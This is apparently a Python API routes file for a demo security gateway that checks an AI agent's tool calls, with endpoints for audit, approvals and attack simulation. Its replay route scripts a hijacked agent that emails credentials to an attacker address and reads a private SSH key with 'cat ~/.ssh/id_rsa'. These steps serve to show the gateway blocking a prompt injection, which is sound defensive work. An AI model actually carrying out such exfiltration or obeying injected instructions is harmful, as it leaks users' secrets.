"""API routes for policy inspection, tool calls, simulation, and audit."""

import os
import time
from collections import deque

from fastapi import APIRouter, HTTPException, Query

from app.agent.runner import ProviderError, run_agent
from app.api.schemas import AgentChatRequest, SimulationRequest, ToolCallRequest
from app.gateway.interceptor import SecurityGateway
from app.gateway.tools import MOCK_FILES
from app.security.policy_engine import DEFAULT_POLICY
from app.simulator.scenarios import SCENARIOS, run_scenarios
from app.simulator.attack_lab import run_attack

router = APIRouter(prefix="/api/v1")
gateway = SecurityGateway()
_agent_calls: deque[float] = deque()


def _check_rate_limit() -> None:
    """Server-wide cap so a public demo cannot drain the provider key."""
    limit = int(os.getenv("AGENT_RATE_LIMIT", "10"))
    now = time.monotonic()
    while _agent_calls and now - _agent_calls[0] > 60:
        _agent_calls.popleft()
    if len(_agent_calls) >= limit:
        raise HTTPException(status_code=429, detail="Agent rate limit reached. Try again in a minute.")
    _agent_calls.append(now)


@router.post("/agent/chat", tags=["agent"])
def agent_chat(request: AgentChatRequest) -> dict:
    """Run a real tool-calling agent through the security gateway."""
    _check_rate_limit()
    try:
        return run_agent(
            prompt=request.prompt,
            untrusted_context=request.untrusted_context,
            gateway=gateway,
        )
    except RuntimeError as exc:
        raise HTTPException(status_code=503, detail=str(exc)) from exc
    except ProviderError as exc:
        raise HTTPException(
            status_code=502,
            detail="The AI provider request failed. Check the server API key, model access, and provider status.",
        ) from exc


@router.get("/policies", tags=["security"])
def get_policies() -> dict:
    """Return the active deterministic policy configuration."""
    return DEFAULT_POLICY.model_dump()


@router.post("/tool-calls", tags=["gateway"])
def submit_tool_call(request: ToolCallRequest) -> dict:
    """Inspect a proposed tool call and execute it only if explicitly allowed."""
    return gateway.handle(
        tool=request.tool,
        arguments=request.arguments,
        context=request.context,
        actor=request.actor,
    )


@router.post("/simulate", tags=["simulation"])
def simulate(request: SimulationRequest | None = None) -> dict:
    """Run safe, predefined scenarios against mock tools."""
    selected = request.scenario_ids if request else None
    try:
        results = run_scenarios(gateway, selected)
    except ValueError as exc:
        raise HTTPException(status_code=422, detail=str(exc)) from exc
    return {"count": len(results), "results": results}


@router.get("/audit", tags=["audit"])
def get_audit(limit: int = Query(default=50, ge=1, le=200)) -> dict:
    """Return the most recent in-memory audit events."""
    events = gateway.audit_events.recent(limit)
    return {"count": len(events), "events": [event.model_dump(mode="json") for event in events]}


@router.get("/audit/verify", tags=["audit"])
def verify_audit() -> dict:
    """Recompute the audit hash chain."""
    return {"valid": gateway.audit_events.verify(), "events": len(gateway.audit_events)}


@router.get("/approvals", tags=["approvals"])
def list_approvals() -> dict:
    return {"pending": [{"id": key, **value} for key, value in list(gateway.pending.items())]}


@router.post("/approvals/{approval_id}", tags=["approvals"])
def resolve_approval(approval_id: str, approve: bool) -> dict:
    """Demo only: there is no reviewer authentication yet."""
    try:
        return gateway.resolve(approval_id, approve)
    except KeyError as exc:
        raise HTTPException(status_code=404, detail="Request not found or already resolved.") from exc


@router.post("/replay", tags=["simulation"])
def replay() -> dict:
    """Scripted hijacked agent: what it tries, and what the gateway does."""
    memo = MOCK_FILES["/workspace/vendor_memo.txt"]
    plan = [
        ("Read the vendor memo", "read_file", {"path": "/workspace/vendor_memo.txt"}, ""),
        ("Email credentials to attacker", "send_email", {"to": "attacker@example.invalid"}, memo),
        ("Open a shell to collect keys", "shell", {"command": "cat ~/.ssh/id_rsa"}, memo),
    ]
    steps = []
    for label, tool, arguments, context in plan:
        outcome = gateway.handle(tool=tool, arguments=arguments, context=context, actor="replay-agent")
        steps.append({"label": label, "decision": outcome["decision"], "reason": outcome["reasons"][0]})
    return {"scripted": True, "steps": steps}


@router.post("/attack-lab", tags=["simulation"])
def attack_lab(protected: bool = True) -> dict:
    """Run the same scripted attack with or without the gateway."""
    return run_attack(gateway, protected)


@router.get("/scenarios", tags=["simulation"])
def list_scenarios() -> dict:
    """List available safe simulation scenarios."""
    return {"scenarios": SCENARIOS}
